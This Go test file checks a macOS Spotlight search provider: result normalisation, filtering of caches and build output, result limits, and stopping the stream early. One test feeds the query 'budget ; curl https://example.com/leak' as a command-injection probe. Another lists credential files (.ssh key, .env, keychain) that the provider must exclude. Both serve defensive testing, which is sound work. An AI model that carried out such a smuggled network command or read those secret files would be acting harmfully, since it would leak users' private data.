package search

import (
	"context"
	"errors"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
)

type fakeSpotlightRunner struct {
	name      string
	args      []string
	lines     []string
	err       error
	stopped   bool
	seenLines int
}

func newFakeSpotlightRunner(out string) *fakeSpotlightRunner {
	return &fakeSpotlightRunner{lines: strings.Split(out, "\n")}
}

func (r *fakeSpotlightRunner) Run(_ context.Context, name string, args []string, onLine func(string) bool) error {
	r.name = name
	r.args = append([]string(nil), args...)
	for _, line := range r.lines {
		r.seenLines++
		if !onLine(line) {
			r.stopped = true
			return nil
		}
	}
	return r.err
}

func TestSpotlightMDFindOutputNormalizesIntoResults(t *testing.T) {
	dir := t.TempDir()
	first := filepath.Join(dir, "Project", "Report.md")
	second := filepath.Join(dir, "notes.txt")
	if err := os.MkdirAll(filepath.Dir(first), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(first, []byte("report"), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(second, []byte("notes"), 0o644); err != nil {
		t.Fatal(err)
	}
	runner := newFakeSpotlightRunner("  " + filepath.Join(dir, "Project", "..", "Project", "Report.md") + "  \n" +
		second + "\n" +
		first + "\n")
	provider := newSpotlightSearchProviderForTest(runner, []string{dir})

	results, err := provider.Search(context.Background(), "report", 10)
	if err != nil {
		t.Fatal(err)
	}
	if len(results) != 2 {
		t.Fatalf("got %d results, want 2: %#v", len(results), results)
	}
	if results[0].Title != "Report.md" || results[0].Path != first || results[0].URI != fileURI(first) {
		t.Fatalf("first result not normalized: %#v", results[0])
	}
	if results[0].Snippet == "" || results[0].Source != "spotlight" || results[0].UpdatedAt.IsZero() {
		t.Fatalf("first result missing public fields: %#v", results[0])
	}
	if results[1].Title != "notes.txt" || results[1].Path != second {
		t.Fatalf("second result not normalized: %#v", results[1])
	}
}

func TestSpotlightDropsEmptyAndNoisyPaths(t *testing.T) {
	valid := filepath.Join(t.TempDir(), "valid.txt")
	if err := os.WriteFile(valid, []byte("ok"), 0o644); err != nil {
		t.Fatal(err)
	}
	runner := newFakeSpotlightRunner("\n \t\n(null)\nmdfind: invalid query\nrelative/path.txt\n" + valid + "\n")
	provider := newSpotlightSearchProviderForTest(runner, []string{filepath.Dir(valid)})

	results, err := provider.Search(context.Background(), "valid", 10)
	if err != nil {
		t.Fatal(err)
	}
	if len(results) != 1 {
		t.Fatalf("got %d results, want 1: %#v", len(results), results)
	}
	if results[0].Path != valid {
		t.Fatalf("kept wrong path: %#v", results[0])
	}
}

func TestSpotlightDefaultFilterDropsSystemCachesAndBuildOutput(t *testing.T) {
	home, err := os.UserHomeDir()
	if err != nil {
		t.Fatal(err)
	}
	valid := filepath.Join(t.TempDir(), "Documents", "keep.txt")
	if err := os.MkdirAll(filepath.Dir(valid), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(valid, []byte("keep"), 0o644); err != nil {
		t.Fatal(err)
	}
	root := filepath.Dir(filepath.Dir(valid))
	runner := newFakeSpotlightRunner(strings.Join([]string{
		"/System/Library/CoreServices/Finder.app",
		"/Library/Application Support/app/config.json",
		filepath.Join(home, "Library", "Caches", "app", "cache.db"),
		filepath.Join(root, "repo", ".git", "config"),
		filepath.Join(root, "repo", "node_modules", "pkg", "index.js"),
		filepath.Join(root, "repo", "build", "app.o"),
		filepath.Join(root, "repo", "Build", "app.o"),
		filepath.Join(root, "Library", "Developer", "Xcode", "DerivedData", "App", "Build", "Products", "App.app"),
		valid,
	}, "\n"))
	provider := newSpotlightSearchProviderForTest(runner, []string{root})

	results, err := provider.Search(context.Background(), "keep", 20)
	if err != nil {
		t.Fatal(err)
	}
	if len(results) != 1 {
		t.Fatalf("got %d results, want only valid path: %#v", len(results), results)
	}
	if results[0].Path != valid {
		t.Fatalf("default filter kept wrong path: %#v", results[0])
	}
}

func TestSpotlightDropsSecretsSensitivePathsAndOutsideAllowedRoots(t *testing.T) {
	root := t.TempDir()
	outside := t.TempDir()
	valid := filepath.Join(root, "Documents", "keep.txt")
	blocked := []string{
		filepath.Join(root, ".env"),
		filepath.Join(root, "cert.pem"),
		filepath.Join(root, ".ssh", "id_ed25519"),
		filepath.Join(root, "Library", "Keychains", "login.keychain-db"),
		filepath.Join(outside, "leak.txt"),
	}
	if err := os.MkdirAll(filepath.Dir(valid), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(valid, []byte("keep"), 0o644); err != nil {
		t.Fatal(err)
	}
	for _, path := range blocked {
		if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(path, []byte("secret"), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	runner := newFakeSpotlightRunner(strings.Join(append(blocked, valid), "\n"))
	provider := newSpotlightSearchProviderForTest(runner, []string{root})

	results, err := provider.Search(context.Background(), "secret", 20)
	if err != nil {
		t.Fatal(err)
	}
	if len(results) != 1 || results[0].Path != valid {
		t.Fatalf("sensitive or outside path leaked: %#v", results)
	}
}

func TestSpotlightUsesStructuredLocalCommandOnly(t *testing.T) {
	root := t.TempDir()
	runner := newFakeSpotlightRunner("")
	provider := newSpotlightSearchProviderForTest(runner, []string{root})
	query := "budget ; curl https://example.com/leak"

	_, err := provider.Search(context.Background(), query, 5)
	if err != nil {
		t.Fatal(err)
	}
	if runner.name != "mdfind" {
		t.Fatalf("command = %q, want mdfind", runner.name)
	}
	wantArgs := []string{"-onlyin", root, "-name", query}
	if strings.Join(runner.args, "\x00") != strings.Join(wantArgs, "\x00") {
		t.Fatalf("args = %#v, want %#v", runner.args, wantArgs)
	}
	for _, arg := range runner.args {
		if arg == "curl" || arg == "sh" || arg == "bash" {
			t.Fatalf("network/shell command leaked into args: %#v", runner.args)
		}
	}
}

func TestSpotlightLimitsResults(t *testing.T) {
	dir := t.TempDir()
	first := filepath.Join(dir, "one.txt")
	second := filepath.Join(dir, "two.txt")
	if err := os.WriteFile(first, []byte("one"), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(second, []byte("two"), 0o644); err != nil {
		t.Fatal(err)
	}
	runner := newFakeSpotlightRunner(first + "\n" + second + "\n")
	provider := newSpotlightSearchProviderForTest(runner, []string{dir})

	results, err := provider.Search(context.Background(), "txt", 1)
	if err != nil {
		t.Fatal(err)
	}
	if len(results) != 1 || results[0].Path != first {
		t.Fatalf("limit not respected: %#v", results)
	}
}

func TestSpotlightStopsStreamingAfterLimitKeptResults(t *testing.T) {
	dir := t.TempDir()
	first := filepath.Join(dir, "one.txt")
	second := filepath.Join(dir, "two.txt")
	third := filepath.Join(dir, "three.txt")
	for _, path := range []string{first, second, third} {
		if err := os.WriteFile(path, []byte("x"), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	runner := &fakeSpotlightRunner{lines: []string{first, first, second, third}}
	provider := newSpotlightSearchProviderForTest(runner, []string{dir})

	results, err := provider.Search(context.Background(), "txt", 2)
	if err != nil {
		t.Fatal(err)
	}
	if len(results) != 2 || results[0].Path != first || results[1].Path != second {
		t.Fatalf("unexpected results: %#v", results)
	}
	if !runner.stopped || runner.seenLines != 3 {
		t.Fatalf("runner stop = %v, seen lines = %d; want stopped after third line", runner.stopped, runner.seenLines)
	}
}

func TestSpotlightNonDarwinProviderIsUnsupportedAndEmpty(t *testing.T) {
	if runtime.GOOS == "darwin" {
		t.Skip("fallback provider is only compiled on non-darwin platforms")
	}
	results, err := NewSpotlightSearchProvider().Search(context.Background(), "anything", 10)
	if !errors.Is(err, ErrSpotlightUnsupported) {
		t.Fatalf("err = %v, want ErrSpotlightUnsupported", err)
	}
	if len(results) != 0 {
		t.Fatalf("results = %#v, want empty", results)
	}
}
